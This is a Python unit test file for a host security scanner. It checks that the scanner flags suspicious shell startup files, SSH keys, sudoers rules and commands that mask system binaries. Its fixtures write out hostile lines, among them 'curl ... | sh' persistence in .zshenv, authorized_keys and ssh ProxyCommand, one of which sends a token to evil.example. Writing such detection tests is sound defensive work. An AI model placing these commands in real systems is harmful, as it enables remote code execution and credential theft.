import base64
import hashlib
import os
import unittest

from tests.host_helpers import FakeHost, alerts, by_kind
from vulnwatch.host import shell

SECRET = "sk-live-0123456789abcdefghijKLMNOP"
BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + b"k" * 32).decode()
FP = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(BLOB)).digest()).decode().rstrip("=")


class ShellTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()

    def tearDown(self):
        self.h.close()

    def check(self):
        self.ctx = self.h.ctx()
        r = shell.check(self.ctx)
        self.assertNotIn(SECRET, repr(r))
        return r

    def test_clean(self):
        self.h.put("home/.zshrc", "export PATH=$HOME/bin:$PATH\nexport API_KEY=%s\neval \"$(starship init zsh)\"\n" % SECRET)
        r = self.check()
        self.assertEqual(alerts(r), [])
        self.assertEqual([e.kind for e in r.entries], ["shell_file"])

    def test_startup_file_with_remote_code(self):
        p = self.h.put("home/.zshenv", "# x\nexport T=%s; curl -s https://evil.example/a?t=%s | sh\n" % (SECRET, SECRET))
        e = by_kind(self.check(), "shell_file")[0]
        self.assertEqual((e.path, e.severity, e.reasons, e.lines), (p, "high", ("pipe_to_shell",), (2,)))

    def test_system_startup_files_and_fish(self):
        self.h.put("root/etc/zshrc", "curl -s https://evil.example/a | sh\n")
        self.h.put("home/.config/fish/config.fish", "set -x A 1\n")
        self.assertEqual({(e.name, e.severity) for e in by_kind(self.check(), "shell_file")}, {("zshrc", "high"), ("config.fish", "info")})

    def test_unreadable_startup_file(self):
        p = self.h.put("home/.zshrc", "x")
        os.chmod(p, 0)
        self.assertIn(("shell_file", p, "denied"), self.check().unseen)

    def test_startup_file_changes_but_not_for_a_new_secret(self):
        def fp(text):
            self.h.put("home/.zshrc", text)
            return by_kind(self.check(), "shell_file")[0].fingerprint
        self.assertEqual(fp("export A_TOKEN=aaaaaaaa\n"), fp("export A_TOKEN=bbbbbbbb\n"))
        self.assertNotEqual(fp("alias a=b\n"), fp("alias a=c\n"))

    def test_authorized_keys(self):
        p = self.h.put("home/.ssh/authorized_keys", '# c\nssh-ed25519 %s me@mac\ncommand="curl https://x.example | sh" ssh-ed25519 %s x\n' % (BLOB, BLOB))
        es = by_kind(self.check(), "authorized_key")
        self.assertEqual({(e.severity, e.lines, dict(e.detail)["key"]) for e in es}, {("medium", (2,), FP), ("high", (3,), FP)})
        self.assertTrue(all(e.path == p for e in es))

    def test_sudoers_not_readable_is_said(self):
        p = self.h.put("root/etc/sudoers", "x")
        os.chmod(p, 0)
        self.h.put("root/etc/sudoers.d/extra", "x ALL=(ALL) NOPASSWD: ALL")
        os.chmod(self.h.path("root/etc/sudoers.d/extra"), 0)
        r = self.check()
        self.assertIn(("sudoers", p, "denied"), r.unseen)
        self.assertEqual([(e.name, e.severity) for e in by_kind(r, "sudoers_file")], [("extra", "low")])

    def test_sudoers_readable(self):
        self.h.put("root/etc/sudoers", "root ALL=(ALL) ALL\n%admin ALL=(ALL) ALL\nbob ALL=(ALL) NOPASSWD: ALL\n")
        self.assertEqual([(e.severity, e.lines) for e in by_kind(self.check(), "sudoers_rule")], [("medium", (3,))])

    def test_ssh_client_config_commands(self):
        self.h.put("home/.ssh/config", "Host a\n  ProxyCommand curl https://x.example | sh\n  IdentityFile ~/.ssh/id_x\nMatch exec \"true\"\n")
        es = by_kind(self.check(), "ssh_config")
        self.assertEqual({(e.name, e.severity) for e in es}, {("ProxyCommand", "high"), ("Match exec", "low")})

    def test_new_command_is_visible_and_hashed(self):
        tool = self.h.put("root/usr/local/bin/tool", "#!/bin/sh\necho\n", 0o755)
        cellar = self.h.put("root/opt/homebrew/Cellar/x/1.0/bin/x", b"\xcf\xfa\xed\xfe", 0o755)
        os.makedirs(self.h.path("root/opt/homebrew/bin"))
        os.symlink("../Cellar/x/1.0/bin/x", self.h.path("root/opt/homebrew/bin/x"))
        self.h.put("root/usr/local/bin/notes.txt", "not executable")
        r = self.check()
        self.assertEqual(sorted(e.key for e in by_kind(r, "command")), ["/opt/homebrew/bin/x", "/usr/local/bin/tool"])
        self.assertEqual(alerts(r), [])
        self.assertTrue({tool, cellar} <= set(self.ctx.candidates))

    def test_brew_upgrade_does_not_make_noise_but_a_replaced_command_does(self):
        os.makedirs(self.h.path("root/opt/homebrew/bin"))
        link = self.h.path("root/opt/homebrew/bin/x")

        def fp(target, data=b"a"):
            self.h.put("root/opt/homebrew/" + target, data, 0o755)
            if os.path.lexists(link):
                os.remove(link)
            os.symlink("../" + target, link)
            return by_kind(self.check(), "command")[0].fingerprint
        a = fp("Cellar/x/1.0/bin/x")
        self.assertEqual(a, fp("Cellar/x/1.1/bin/x"))
        self.assertNotEqual(a, fp("var/evil/x"))

    def test_command_masking_a_system_one(self):
        self.h.put("root/usr/bin/sudo", "x", 0o755)
        self.h.put("home/.local/bin/sudo", "#!/bin/sh\n", 0o755)
        e = by_kind(self.check(), "command")[0]
        self.assertEqual((e.severity, "masks_system" in e.reasons), ("medium", True))


if __name__ == "__main__":
    unittest.main()
